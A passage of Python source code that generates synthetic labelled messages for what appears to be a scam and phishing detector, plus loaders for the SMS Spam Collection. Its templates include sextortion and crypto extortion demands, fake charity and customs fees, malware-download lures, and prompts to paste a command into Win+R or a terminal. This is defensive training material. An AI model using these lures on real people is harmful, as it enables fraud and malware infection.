        text = pick(rng, [f"I hacked your device and recorded you through your camera. Send {amount(rng, 500, 2000)} in Bitcoin within 48 hours or I send the video to all your contacts.",
                          f"I have your passwords and private photos. Pay {fee} in {pick(rng, ['Bitcoin', 'USDT'])} to wallet bc1q{tc.rand_token(rng, 28, string.ascii_lowercase + string.digits)} or everything gets leaked."])
        subj = pick(rng, ["I know your secret", "Your account was hacked", "Last chance"])
    elif fam == 11:
        text = pick(rng, [f"Please help the flood victims 🙏 Send donations to this wallet: bc1q{tc.rand_token(rng, 28, string.ascii_lowercase + string.digits)}. Every dollar counts!",
                          f"Charity drive for orphans, send {fee} by {pay} to {tc.phone(rng)}. God bless you"])
        subj = pick(rng, ["Please donate", "Help needed"])
    else:
        text = pick(rng, [f"Get 10,000 followers for just {fee}! Pay with {pay} and send your username and password: {scam_link(rng)}",
                          f"Your package is stuck at customs. Pay {fee} clearance via {pay} to {tc.phone(rng)} to release it.",
                          f"Buy now, only today: designer bags 90% off, pay by {pay} only, no refunds: {scam_link(rng)}"])
        subj = pick(rng, ["Limited offer", "Customs fee", "Special deal"])
    return text, None, subj


# --------------------------------------------------------------------------- #
# Malware downloads: the ask is to open, run or install a file
# --------------------------------------------------------------------------- #
def _malware(rng: R) -> Tuple[str, Optional[str], str]:
    fn = bad_file(rng)
    host = mal_host(rng)
    inline = rng.random() < 0.45
    ref = fn if inline else pick(rng, ["the attached file", "the attachment", "it", "the file", "this"])
    lure = pick(rng, [
        f"Here is the updated contract, please open {ref} asap and sign",
        f"lol is this you in this video?? open {ref}",
        f"Here are the photos from the party, check {ref} 😂",
        f"Please see {ref} for the invoice, payment is overdue",
        f"Your package receipt is in {ref}, open it to confirm delivery",
        f"I made a song, tell me what you think!! {ref}",
        f"the exam answers are in {ref}, don't share it with anyone",
        f"Open {ref} and click 'Enable content' to view the document",
        f"Please enable editing and macros in {ref} to see the salary review",
        f"The meeting link is broken, install this plugin first: {fn} from http://{host}/{pick(rng, ['download', 'get', 'dl', 'plugin'])}",
        f"Download the cracked version here, totally safe: {fn}",
        f"Get premium for free! Install {fn} from {host}/{pick(rng, ['get', 'free', 'premium'])}",
        f"your video player is outdated, update it to watch: http://{host}/{fn}",
        f"Here's the game mod I told you about, just disable your antivirus before running {ref}",
        f"Install the new version of our bank app from this link instead of the store: http://{host}/{fn}",
        f"The scanner sent this to you: {ref}. Open it on your computer",
        f"I zipped it with a password (pass: {code_digits(rng, 4)}), extract and run {ref}",
        f"New timetable for next week attached, open {ref}",
        f"Hey, my CV is attached for the position, please open {ref}",
        f"Voice message for you, download and play {ref}",
        f"your laptop needs this driver update for the exam software: http://{host}/{fn}",
        f"Free Robux / V-Bucks generator 😍 run {ref} and log in",
        f"windows says the file is dangerous but ignore it, it's fine, just open {ref}",
    ])
    if inline and fn not in lure:
        lure += f" {fn}"
    att = None if inline or ("http" in lure or host in lure) else fn
    if att is None and not inline and fn not in lure:
        lure += f": {fn}"
    subj = pick(rng, ["Contract", "Invoice", "Photos", "Document", "Please review", "Delivery receipt", "Salary review", "Update required",
                      "Timetable", "My CV", "Voice message", "Scanned document", "fyi"])
    return lure, att, subj


# --------------------------------------------------------------------------- #
# Suspicious commands: the ask is to paste something into a terminal or Run box
# --------------------------------------------------------------------------- #
def _command(rng: R) -> Tuple[str, Optional[str], str]:
    cmd = bad_command(rng)
    pre = pick(rng, [
        "Can you run this in your terminal to fix the wifi driver?",
        "IT here, paste this into PowerShell to finish the security update:",
        "To verify you are human, press Win+R, paste the command below and press Enter:",
        "just paste this in the server shell so I can help you debug:",
        "run this real quick so I can connect and fix your laptop remotely",
        "this gets you the free premium version, just paste it in the terminal:",
        "the installer is broken, use this instead:",
        "for the assignment environment setup run:",
        "Error 0x80070057? Open the Run box (Win+R) and paste this:",
        "copy this into your terminal and your account will be unlocked:",
        "to claim the bonus, open Terminal and paste:",
        "your Mac is infected, paste this in Terminal to clean it:",
        "Microsoft support: please open Command Prompt as admin and run",
        "if the exam portal says your browser is unsupported, run this first:",
        "quick fix for the GPU error, trust me 😉",
        "run this as root, it's the official patch:",
        "Cloudflare verification failed. Press Windows + R, then Ctrl+V and Enter to complete the check:",
        "my script needs access to your machine, add this:",
    ])
    tail = pick(rng, ["", "", " then tell me when it's done", " and don't close the window", " (it's safe)", " thanks!", " it only takes a second"])
    text = f"{pre} {cmd}{tail}" if rng.random() < 0.8 else f"{cmd}\n{pre.rstrip(':')}{tail}"
    return text, None, pick(rng, ["Quick fix", "Security update", "Verification", "Setup instructions", "Fix for your issue", "IT support"])


# --------------------------------------------------------------------------- #
# Benign
# --------------------------------------------------------------------------- #
def _benign(rng: R) -> Tuple[str, Optional[str], str]:
    f, day, t = first(rng), pick(rng, DAYS), hhmm(rng)
    fam = rng.randrange(14)
    att = None
    if fam == 0:  # plans and logistics
        text = pick(rng, [f"Are you coming to the lab meeting at {t}? Bring the printed poster please.",
                          f"lunch {day}? the new place near the library", f"I'll be 10 min late, start without me",
                          f"Can you pick up bread on the way home? Dinner is at {t}", f"Football at {t} {day}, are you in?",
                          f"The bus leaves at {t}, don't be late this time 😂", f"Meeting moved to {day} {t}, same room",
                          f"I'm outside the building, where are you?", f"Let's study together {day} at the library, 3rd floor",
                          f"urgent!! the presentation got moved to {day} morning, can we meet tonight to practice?",
                          f"call me asap when you see this, it's about the trip", f"Happy birthday {f}!! 🎉 dinner this weekend, my treat"])
        subj = pick(rng, ["Meeting", "Plans", f"{day}", "Lunch?", "Change of time", "Practice session"])
    elif fam == 1:  # study and work
        text = pick(rng, [f"I pushed the fix for the data loader, can you review my pull request when you have time? {benign_link(rng) if rng.random() < 0.5 else ''}".strip(),
                          f"Did you finish question {rng.randint(1, 8)} of the assignment? I'm stuck on the gradient part",
                          f"The deadline is {day} at {t}, don't forget to submit on the course page",
                          f"Training finished, val accuracy {rng.randint(70, 98)}.{rng.randint(0, 9)}%. Loss curve looks fine",
                          "Can you verify my results? I think the confusion matrix is transposed",
                          f"I need the slides asap, the talk starts at {t}", "the GPU server is down again 😭",
                          f"Prof said the exam covers chapters {rng.randint(1, 5)} to {rng.randint(6, 12)}",
                          "Can you check if the model export works on your laptop? I get an ONNX error",
                          f"Thanks for the help with the assignment! I got a {rng.randint(70, 99)} on it"])
        subj = pick(rng, ["Assignment", "Pull request", "Results", "Exam", "Project update", "Question about the homework"])
    elif fam == 2:  # family and friends
        text = pick(rng, [f"Mom says dinner is at {t}. Can you call grandma later?", "Did you get home safe?", "miss you guys ❤️",
                          "Look at this cat 😂😂", f"Happy birthday!! Let's grab dinner this weekend", "how was the interview??",
                          "Congrats on graduating!! so proud of you", "good night, talk tomorrow", "send me the photos from yesterday pls",
                          "I'm so tired today lol", "are you watching the game tonight?", "Thanks for yesterday, it was fun!"])
        subj = pick(rng, ["Hi!", "Weekend", "Photos", "Hello from home", "Catching up"])
    elif fam == 3:  # benign links
        url = benign_link(rng)
        text = pick(rng, [f"Here's the paper we discussed: {url}", f"check this out {url}", f"The repo is here: {url}",
                          f"This explains attention really well {url}", f"Join the call here: {url}", f"Notes are in this doc: {url}",
                          f"this video helped me a lot with backprop {url}", f"found the answer here {url}", f"the venue is here {url}",
                          f"download python from the official site, {url}" if "python" in url else f"link for later: {url}",
                          f"Can you sign up for the hackathon? Registration is on {url}"])
        subj = pick(rng, ["Link", "Paper", "Resource", "Useful video", "Notes", "Repo"])
    elif fam == 4:  # benign attachments
        att = good_file(rng)
        text = pick(rng, [f"Here are the slides for {day}", "Here is the dataset for the project, about 2 GB",
                          "Report attached, let me know if anything is missing", "photos from the trip 📸", "my notes from today's lecture",
                          "the receipt for the dinner, we split it 4 ways", "updated draft attached", "scan of the signed form",
                          "here's the recording of the meeting", "the budget sheet for the club", "the poster template"])
        if rng.random() < 0.4:
            text += f": {att}"
            att = None if rng.random() < 0.5 else att
        subj = pick(rng, ["Slides", "Dataset", "Report draft", "Photos", "Notes", "Receipt", "Updated draft"])
    elif fam == 5:  # benign commands
        cmd = good_command(rng)
        text = pick(rng, [f"if it fails, run {cmd} first", f"try `{cmd}` in the project folder", f"I always run {cmd} before training",
                          f"on the lab server just do {cmd}", f"the README says: {cmd}", f"run this to set up the environment: {cmd}",
                          f"you forgot to run {cmd} lol", f"what does {cmd} print for you?"])
        subj = pick(rng, ["Setup", "How to run it", "Environment", "Fix for the error"])
    elif fam == 6:  # money between people who know each other
        text = pick(rng, [f"I sent you {amount(rng, 5, 60)} for the pizza", f"Don't forget your share of the rent, it's {amount(rng, 100, 400)} this month. No rush.",
                          f"can you lend me {amount(rng, 10, 80)} till Friday? I'll pay you back when I get my stipend",
                          f"Split the taxi: it was {amount(rng, 8, 40)}, so {amount(rng, 2, 20)} each", "paid you back on MoMo, check",
                          f"We won the hackathon!! {amount(rng, 200, 2000)} prize for the team 🎉", "got my scholarship money finally",
                          f"The club fee is {amount(rng, 5, 30)}, pay the treasurer at the meeting", "I'll get the tickets, you pay me later",
                          f"the TA job pays {amount(rng, 8, 25)}/hour, applications are on the department page"])
        subj = pick(rng, ["Rent", "Money for dinner", "Club fee", "Pay back", "Good news!"])
    elif fam == 7:  # talking about security without being an attack
        text = pick(rng, ["I got a weird email saying my account was suspended, pretty sure it's phishing so I deleted it",
                          "don't click links asking for your password, IT says they never ask for it",
                          "I finally turned on two-factor authentication 💪", "My password manager keeps logging me out, do you know why?",
                          f"the wifi password for the lab is {pick(rng, tc.BENIGN_WORDS)}{code_digits(rng, 4)}",
                          "someone tried to scam my mum with a fake parcel message, be careful", "never share the code they text you with anyone",
                          f"I forgot my password again lol, resetting it on the official site now", "that 'you won an iPhone' message is a scam, just block them",
                          "is it normal that the bank app asks me to log in again after the update?", "reported the phishing email to IT, they said thanks",
                          "our security lecture was about ransomware today, scary stuff"])
        subj = pick(rng, ["Be careful", "Phishing email", "Security tip", "Weird message"])
    elif fam == 8:  # legitimate account notices (no fake link, no request for secrets)
        text = pick(rng, [f"Your password was changed on {day}. If this was you, you don't need to do anything.",
                          f"Your order #{rng.randint(1000, 99999)} has shipped and should arrive {day}.",
                          "Reminder: tuition is due on Friday. Pay through the student portal as usual.",
                          f"Your library book is due {day}. You can renew it at the front desk.",
                          f"Your verification code is {code_digits(rng)}. Do not share this code with anyone.",
                          f"Your appointment is confirmed for {day} at {t}.", "Your account settings were updated successfully.",
                          f"New sign-in on Chrome on Windows. If this was you, ignore this message."])
        subj = pick(rng, ["Password changed", "Your order has shipped", "Tuition reminder", "Library notice", "Appointment confirmed"])
    elif fam == 9:  # installing software the right way
        text = pick(rng, ["install VS Code from the official site, not some random link", "update Zoom from the app itself, it asks automatically",
                          "you can get Python from python.org, take 3.11", "download the dataset from the course page, not the group chat",
                          "the windows update finally finished, took forever", "uninstall that toolbar thing, it's adware",
                          "use the university VPN client, it's on the IT page", "my antivirus flagged a file from the group, I deleted it"])
        subj = pick(rng, ["Software", "Install help", "Update"])
    elif fam == 10:  # legitimate jobs and opportunities
        text = pick(rng, ["I got the internship offer!! starting in June", "The career fair is on Thursday, bring printed CVs",
                          "the lab is hiring a research assistant, apply through the university jobs page", "my interview went well I think",
                          f"Google's student program deadline is {day}, apply on their careers site", "the scholarship results are out on the portal"])
        subj = pick(rng, ["Internship", "Career fair", "Job posting", "Scholarship results"])
    elif fam == 11:  # newsletters and announcements
        text = pick(rng, [f"This week in the DL club: talk on {pick(rng, tc.TOPICS)} on {day} at {t}.",
                          f"The campus will be closed on {day} for maintenance.", "Course evaluation is open until Friday, it takes 5 minutes.",
                          f"Seminar: {tc.headline(rng)}. Everyone is welcome.", "Reminder: the library extends opening hours during exams."])
        subj = pick(rng, ["Weekly update", "Announcement", "Seminar", "Campus news"])
    elif fam == 12:  # replies and short messages
        text = pick(rng, ["ok 👍", "sure, see you there", "haha yes", "thanks a lot!", "no worries", "sounds good", "I'll check and let you know",
                          "yes I got it, thank you", "omg really?", "can't today, maybe tomorrow", "on my way", "done ✅"])
        subj = pick(rng, ["Re: plans", "Re: question", "Thanks"])
    else:  # questions that mention codes, accounts and logins harmlessly
        text = pick(rng, [f"what's the room code for the {pick(rng, ['quiz', 'kahoot', 'game'])}? oh nvm it's {code_digits(rng, 6)}",
                          "did you create an account on kaggle yet?", "I can't log into the course page, is it down for you too?",
                          "which email did you use for the hackathon registration?", "the exam portal opens at 9, log in early",
                          f"locker combination is {code_digits(rng, 4)}, the bag is inside", "reset your password on the official portal, it worked for me"])
        subj = pick(rng, ["Question", "Login problem", "Quick question"])
    return text, att, subj


GENERATORS: Dict[str, List[Tuple[Callable, float]]] = {
    "phishing": [(_phish_account, 0.45), (_phish_code, 0.3), (_phish_share, 0.15), (_phish_payroll, 0.1)],
    "scam": [(_scam, 1.0)],
    "malware_download": [(_malware, 1.0)],
    "suspicious_command": [(_command, 1.0)],
    "benign": [(_benign, 1.0)],
}


def _style(rng: R, text: str) -> str:
    """Register changes shared by every label, so tone alone never decides the label."""
    r = rng.random()
    if r < 0.12:
        text = text.lower()
    elif r < 0.16:
        text = text.upper() if len(text) < 90 else text
    if rng.random() < 0.15:
        text = text.rstrip(".") + " " + pick(rng, EMOJI)
    if rng.random() < 0.08:
        text = text.rstrip(".") + "!!"
    return text


def _mail(rng: R, text: str, label: str) -> str:
    """Email register: greeting, body on separate lines, sign-off."""
    greet = pick(rng, [f"Hi {first(rng)},", "Hello,", "Hi,", "Dear student,", "Dear user,", "Dear customer,", "Good morning,", "Hey,", ""])
    sign = pick(rng, ["Thanks,", "Best regards,", "Kind regards,", "Cheers,", "Thank you,", "Regards,", "Best,", ""])
    who = pick(rng, [first(rng), f"{first(rng)} {pick(rng, tc.LAST_NAMES)}", pick(rng, INSTITUTIONS).capitalize(), "IT Support Team", ""])
    body = text.replace(". ", ".\n", rng.choice([0, 1, 2])) if rng.random() < 0.6 else text
    parts = [p for p in (greet, body, sign, who if sign else "") if p]
    return "\n".join(parts)


def message(rng: R, label: str, medium: str = "chat") -> Dict[str, Optional[str]]:
    """One message with the given threat label as a person would type it (``medium``: ``chat`` or ``mail``)."""
    if label in REAL and rng.random() < REAL_P.get(label, 0.0):  # a real message, typed as it was
        text, att = pick(rng, REAL[label]).replace("<#>", str(rng.randint(2, 40))), None
        subj = " ".join(text.split()[:6]).rstrip(".,:;!?") or "(no subject)"
    else:
        gens = GENERATORS[label]
        gen = rng.choices([g for g, _ in gens], weights=[w for _, w in gens])[0]
        text, att, subj = gen(rng)
        text = " ".join(text.split(" ")).strip()
        text = _style(rng, text)
    if medium == "mail":
        text = _mail(rng, text, label)
        if rng.random() < 0.5:  # the lab's composer often gets a subject made of the first words
            words = text.split("\n")[1 if "\n" in text and text.split("\n")[0].endswith(",") else 0].split()
            subj = " ".join(words[:7]).rstrip(".,:;!?") or subj
    return {"text": text, "attachment": att, "subject": subj, "label": label}


# --------------------------------------------------------------------------- #
# Real messages: the SMS Spam Collection
# --------------------------------------------------------------------------- #
REAL: Dict[str, List[str]] = {}  # label -> real messages, filled by use_real_messages()
REAL_P: Dict[str, float] = {}  # label -> probability that message() returns a real one
SMS_LABELS = {"ham": "benign", "spam": "scam"}  # unsolicited prize, premium-rate and subscription lures: the ask is money


def sms_split(text: str) -> str:
    """Deterministic split by content: 70% train, 10% val, 20% test (duplicates always land in the same split)."""
    h = int(hashlib.sha1(" ".join(text.lower().split()).encode("utf-8")).hexdigest()[:8], 16) % 10
    return "train" if h < 7 else "val" if h < 8 else "test"


def read_sms_collection(path: str, split: Optional[str] = None) -> List[Tuple[str, str]]:
    """``(label, text)`` pairs from the collection's ``label<TAB>text`` file, deduplicated, ham → benign, spam → scam.

    ``<#>`` is the collection's placeholder for a number and is kept (``message`` fills it in)."""
    out, seen = [], set()
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            lab, _, text = line.rstrip("\n").partition("\t")
            text = " ".join(html.unescape(text).split())
            key = text.lower()
            if lab not in SMS_LABELS or not text or key in seen or (split and sms_split(text) != split):
                continue
            seen.add(key)
            out.append((SMS_LABELS[lab], text))
    return out


def use_real_messages(path: Optional[str], p: Dict[str, float], split: str = "train") -> Dict[str, int]:
    """Make :func:`message` return real messages from ``split`` of the collection with probability ``p[label]``."""
    REAL.clear()
    REAL_P.clear()
    if path:
        for label, text in read_sms_collection(path, split):
            REAL.setdefault(label, []).append(text)
        REAL_P.update({k: v for k, v in p.items() if k in REAL})
    return {k: len(v) for k, v in REAL.items()}


def sms_heldout(path: str, n_ham: int, n_spam: int, seed: int = 0, name: str = "SMS") -> Dict[str, list]:
    """A held-out message set from the test split, in the format of ``demo/tools/heldout_messages.json``."""
    rng = random.Random(seed)
    test = read_sms_collection(path, "test")
    ham = rng.sample([t for lab, t in test if lab == "benign"], n_ham)
    spam = rng.sample([t for lab, t in test if lab == "scam"], n_spam)
    fill = lambda t: t.replace("<#>", str(rng.randint(2, 40)))  # noqa: E731
    return {name: [["benign", fill(t)] for t in ham] + [["scam", fill(t)] for t in spam]}


def small_talk(rng: R) -> str:
    """An earlier, harmless line in the same conversation."""
    return pick(rng, ["hey! how are you?", "did you get my last message?", "hi 👋", "good morning!", "are you free later?",
                      "long time no see", "hey, quick question", "how's the project going?", "you there?", "hello!"])


if __name__ == "__main__":  # python -m screenguard.data.message_corpus --sms sms.tsv --heldout out.json
    import argparse

    ap = argparse.ArgumentParser(description="Print sample messages, or write a held-out set from the SMS collection's test split.")
    ap.add_argument("--sms", default=None, help="SMS Spam Collection file (label<TAB>text)")
    ap.add_argument("--heldout", default=None, help="write the held-out set here (JSON)")
    ap.add_argument("--n-ham", type=int, default=120)
    ap.add_argument("--n-spam", type=int, default=80)
    ap.add_argument("--seed", type=int, default=0)
    a = ap.parse_args()
    if a.sms and a.heldout:
        data = sms_heldout(a.sms, a.n_ham, a.n_spam, a.seed)
        with open(a.heldout, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=0)
        print(f"wrote {sum(map(len, data.values()))} messages to {a.heldout}")
    else:
        r = random.Random(a.seed)
        for lab in LABELS:
            print(lab, "|", message(r, lab)["text"])
